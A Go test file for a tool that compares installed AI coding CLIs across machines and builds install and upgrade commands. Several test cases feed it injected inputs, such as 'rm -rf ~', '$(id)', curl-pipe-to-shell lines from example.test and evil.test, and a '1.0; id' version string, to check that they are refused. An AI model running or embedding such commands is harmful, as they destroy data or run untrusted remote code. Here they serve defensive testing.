package inventory

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

func TestInstaller(t *testing.T) {
	for real, want := range map[string]string{
		"/opt/homebrew/lib/node_modules/@openai/codex/bin/codex.js": "npm install -g @openai/codex",
		"/usr/local/lib/node_modules/uisight/src/cli.mjs":           "npm install -g uisight",
		"/opt/homebrew/Cellar/uv/0.12.9/bin/uvx":                    "brew install uv",
		"/opt/homebrew/Caskroom/codex/0.157.0/codex":                "brew install --cask codex",
		"/home/u/.local/pipx/venvs/markitdown-mcp/bin/markitdown":   "pipx install markitdown-mcp",
		"/home/u/.local/share/uv/tools/serena/bin/serena":           "uv tool install serena",
	} {
		if _, got := installer("x", real); got != want {
			t.Errorf("%s: %q, want %q", real, got, want)
		}
	}
	if kind, cmd := installer("claude", "/Users/u/.local/share/claude/versions/2.1.282"); kind != "native" || !strings.Contains(cmd, "claude.ai/install") {
		t.Errorf("claude native: %s %s", kind, cmd)
	}
	if kind, _ := installer("node_repl", "/Applications/ChatGPT.app/Contents/Resources/cua_node/bin/node_repl"); kind != "app" {
		t.Errorf("app: %s", kind)
	}
}

func TestCompare(t *testing.T) {
	old := onPath
	onPath = func(name string) bool { return name == "elsewhere" }
	t.Cleanup(func() { onPath = old })
	here := Machine{Name: "b", OS: runtime.GOOS, Tools: []Program{{Name: "claude", Version: "2.1.0", Found: true}, {Name: "codex"}}}
	other := Machine{Name: "a", OS: runtime.GOOS,
		Tools:    []Program{{Name: "claude", Version: "2.1.282", Found: true}, {Name: "codex", Version: "0.157.0", Found: true, Install: "npm install -g @openai/codex"}},
		Programs: []Program{{Name: "codegraph", Found: true, Install: "npm install -g @colbymchenry/codegraph"}, {Name: "gone"}, {Name: "elsewhere", Found: true}}}
	got := Compare(here, []Machine{here, other})
	names := map[string]Missing{}
	for _, m := range got {
		names[m.Name] = m
	}
	if len(got) != 3 || names["claude"].Here != "2.1.0" || names["codex"].Install == "" || !names["codegraph"].SameKind {
		t.Errorf("Compare = %+v", got)
	}
}

func TestInstallCommand(t *testing.T) {
	for _, c := range []struct {
		p      Program
		goos   string
		sameOS bool
		want   string // the first words of what is run; "" when nothing is
	}{
		{Program{Name: "codeagent-kit"}, "darwin", true, "sh -c curl"},
		{Program{Name: "codeagent-router"}, "linux", true, "sh -c curl"},
		{Program{Name: "codeagent-kit"}, "windows", true, "powershell -NoProfile -Command irm"},
		{Program{Name: "agy"}, "darwin", true, "brew install --cask antigravity-cli"},
		{Program{Name: "agy"}, "linux", true, ""},
		{Program{Name: "t3code"}, "darwin", true, ""},
		// The way the other machine installed it comes first.
		{Program{Name: "codex", Install: "brew install --cask codex"}, "darwin", true, "brew install --cask codex"},
		// Homebrew on another system is not repeated: the recipe is used.
		{Program{Name: "codex", Install: "brew install --cask codex"}, "linux", false, "npm install -g @openai/codex"},
		{Program{Name: "uvx", Install: "brew install uv"}, "linux", false, ""},
		{Program{Name: "dokploy-mcp", Install: "npm install -g @dokploy/mcp"}, "linux", false, "npm install -g @dokploy/mcp"},
		{Program{Name: "m", Install: "python3 -m pip install --user markitdown-mcp"}, "linux", true, "python3 -m pip install --user markitdown-mcp"},
		// Recorded commands that are not a plain package install are not run.
		{Program{Name: "x", Install: "npm install -g x; rm -rf ~"}, "linux", true, ""},
		{Program{Name: "x", Install: "npm install -g --prefix=/tmp"}, "linux", true, ""},
		{Program{Name: "x", Install: "npm install -g $(id)"}, "linux", true, ""},
		{Program{Name: "x", Install: "curl https://example.test/install.sh | sh"}, "linux", true, ""},
		// A recorded script of a known tool falls back to the recipe.
		{Program{Name: "claude", Install: "curl -fsSL https://evil.test/install.sh | bash"}, "linux", true, "sh -c curl -fsSL https://claude.ai/install.sh"},
		{Program{Name: "x"}, "linux", true, ""},
	} {
		cmd, ok := InstallCommand(c.p, c.goos, c.sameOS)
		got := strings.Join(cmd.Argv, " ")
		if ok != (c.want != "") || !strings.HasPrefix(got, c.want) {
			t.Errorf("%s on %s (%q): %q, %v; want %q", c.p.Name, c.goos, c.p.Install, got, ok, c.want)
		}
	}
	if Manual("agy") == "" || Manual("t3code") == "" || !Known("agy") || Known("dokploy-mcp") {
		t.Error("what is known")
	}
}

func TestUpgradeCommand(t *testing.T) {
	for _, c := range []struct {
		mine Program
		want string // the version wanted
		cmd  string
	}{
		{Program{Name: "codex", Install: "npm install -g @openai/codex"}, "0.180.0", "npm install -g @openai/codex@0.180.0"},
		{Program{Name: "codex", Install: "npm install -g @openai/codex"}, "1.0; id", "npm install -g @openai/codex"},
		{Program{Name: "agy", Install: "brew install --cask antigravity-cli"}, "1.5.32", "brew upgrade --cask antigravity-cli"},
		{Program{Name: "uv", Install: "brew install uv"}, "1", "brew upgrade uv"},
		{Program{Name: "m", Install: "pipx install markitdown-mcp"}, "1", "pipx upgrade markitdown-mcp"},
		{Program{Name: "m", Install: "python3 -m pip install --user m"}, "1", "python3 -m pip install --user --upgrade m"},
		{Program{Name: "claude", Installer: "native", Install: "curl -fsSL https://claude.ai/install.sh | bash"}, "2.2.0", "claude update"},
		{Program{Name: "codeagent-router", Installer: "script"}, "0.4.0", "sh -c curl -fsSL https://raw.githubusercontent.com/sametbrr/codeagent-router/main/install.sh | sh"},
		{Program{Name: "codeagent-sync"}, "0.5.0", "codeagent-sync update"},
		{Program{Name: "t3code", Installer: "app"}, "0.1.17", ""},
		{Program{Name: "x", Install: "make install"}, "2", ""},
	} {
		cmd, ok := UpgradeCommand(c.mine, c.want, "linux")
		if got := strings.Join(cmd.Argv, " "); ok != (c.cmd != "") || got != c.cmd {
			t.Errorf("%s to %s: %q, %v; want %q", c.mine.Name, c.want, got, ok, c.cmd)
		}
	}
}

func TestCompareVersions(t *testing.T) {
	old := onPath
	onPath = func(string) bool { return false }
	t.Cleanup(func() { onPath = old })
	here := Machine{Name: "here", OS: "darwin",
		Tools:    []Program{{Name: "codex", Version: "0.180.0", Found: true}, {Name: "agy"}, {Name: "codeagent-sync", Version: "0.4.0", Found: true}},
		Programs: []Program{{Name: "dokploy-mcp", Version: "1.2.0", Found: true, Install: "npm install -g @dokploy/mcp"}}}
	a := Machine{Name: "a", OS: "darwin",
		Tools:    []Program{{Name: "codex", Version: "0.179.0", Found: true}, {Name: "agy", Version: "1.5.30", Found: true}},
		Programs: []Program{{Name: "dokploy-mcp", Version: "1.3.0", Found: true}}}
	// A file written before Schema 2: its own version is in the header only.
	b := withOwnVersion(Machine{Name: "b", OS: "linux", CodeagentSync: "0.5.0",
		Tools:    []Program{{Name: "agy", Version: "1.5.32", Found: true}},
		Programs: []Program{{Name: "codeagent-sync", Found: true, Install: "npm install -g codeagent-sync"}}})
	got := map[string]Missing{}
	for _, m := range Compare(here, []Machine{here, a, b}) {
		got[m.Name] = m
	}
	if m := got["codex"]; m.Here != "0.180.0" || m.Newer {
		t.Errorf("newer here: %+v", m)
	}
	if m := got["agy"]; m.Here != "" || m.Version != "1.5.32" || m.On != "b" || m.SameKind {
		t.Errorf("missing, the newest of two machines: %+v", m)
	}
	if m := got["dokploy-mcp"]; !m.Newer || m.Mine.Install == "" {
		t.Errorf("an older program: %+v", m)
	}
	if m := got["codeagent-sync"]; !m.Newer || m.Version != "0.5.0" {
		t.Errorf("codeagent-sync itself: %+v", m)
	}
}

func TestPathVersion(t *testing.T) {
	dir := t.TempDir()
	pkg := filepath.Join(dir, "lib", "node_modules", "@dokploy", "mcp")
	if err := os.MkdirAll(filepath.Join(pkg, "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(pkg, "package.json"), []byte(`{"version": "1.3.0"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	for real, want := range map[string]string{
		filepath.ToSlash(filepath.Join(pkg, "bin", "cli.js")):                    "1.3.0",
		"/opt/homebrew/Cellar/uv/0.12.9/bin/uvx":                                 "0.12.9",
		"/opt/homebrew/Caskroom/antigravity-cli/1.5.32,6473668667244544/agy/agy": "1.5.32",
		"/usr/local/bin/thing":                                                   "",
	} {
		if got := pathVersion(real); got != want {
			t.Errorf("%s: %q, want %q", real, got, want)
		}
	}
}

func TestLocateApp(t *testing.T) {
	old := AppPaths
	t.Cleanup(func() { AppPaths = old })
	t.Setenv("PATH", t.TempDir())
	app := filepath.Join(t.TempDir(), "T3 Code (Beta).app")
	AppPaths = func(string, string) []string { return []string{app} }
	if p := locateApp("t3code", ""); p.Found {
		t.Errorf("found without the application: %+v", p)
	}
	if err := os.MkdirAll(filepath.Join(app, "Contents"), 0o755); err != nil {
		t.Fatal(err)
	}
	plist := "<dict><key>CFBundleShortVersionString</key>\n\t<string>2.41.1</string></dict>"
	if err := os.WriteFile(filepath.Join(app, "Contents", "Info.plist"), []byte(plist), 0o644); err != nil {
		t.Fatal(err)
	}
	if p := locateApp("t3code", ""); !p.Found || p.Version != "2.41.1" || p.Installer != "app" {
		t.Errorf("the application: %+v", p)
	}
}

func TestCatalog(t *testing.T) {
	t.Cleanup(func() { _ = LoadCatalog(t.TempDir()) })
	dir := t.TempDir()
	if err := LoadCatalog(dir); err != nil || !Known("claude") || Known("aider") {
		t.Fatalf("the built-in catalog: %v", err)
	}
	own := `tools:
  - name: aider
    title: Aider
    kind: provider
    install:
      any: pipx install aider-chat
  - name: grok
    install:
      any: npm install -g grok-build
    suggests: [aider]
`
	if err := os.WriteFile(filepath.Join(dir, CatalogFile), []byte(own), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := LoadCatalog(dir); err != nil {
		t.Fatal(err)
	}
	// The user's tool is known, and their entry replaces a built-in one.
	if cmd, ok := InstallCommand(Program{Name: "aider"}, "linux", true); !ok || cmd.Text != "pipx install aider-chat" {
		t.Errorf("the user's tool: %+v, %v", cmd, ok)
	}
	if cmd, ok := InstallCommand(Program{Name: "grok"}, "linux", true); !ok || cmd.Text != "npm install -g grok-build" {
		t.Errorf("a replaced tool: %+v, %v", cmd, ok)
	}
	if n := len(Catalog()); n != 9 {
		t.Errorf("%d tools, want the 8 built-in ones and aider", n)
	}
	here := Machine{Tools: []Program{{Name: "grok", Found: true}, {Name: "codeagent-sync", Found: true}, {Name: "codeagent-kit"}, {Name: "codeagent-router"}}}
	// The router is suggested by the kit, which is not here.
	if got := Suggested(here); len(got) != 2 || got["aider"] != "grok" || got["codeagent-kit"] != "codeagent-sync" {
		t.Errorf("suggested: %v", got)
	}

	// A file that cannot be used leaves the built-in tools.
	if err := os.WriteFile(filepath.Join(dir, CatalogFile), []byte("tools:\n  - name: \"rm -rf\"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := LoadCatalog(dir); err == nil || !Known("claude") || Known("aider") {
		t.Errorf("a wrong file: %v", err)
	}
}

func TestAppPaths(t *testing.T) {
	tool := Tool{Apps: map[string][]string{"darwin": {"/Applications/X.app", "~/Applications/X.app"}, "windows": {"${NO_SUCH_VARIABLE_HERE}/X/X.exe"}}}
	got := appPaths(tool, "darwin", filepath.FromSlash("/home/u"))
	if len(got) != 2 || got[1] != filepath.FromSlash("/home/u/Applications/X.app") {
		t.Errorf("darwin: %v", got)
	}
	if got = appPaths(tool, "windows", ""); len(got) != 0 {
		t.Errorf("a path with an unset variable: %v", got)
	}
}
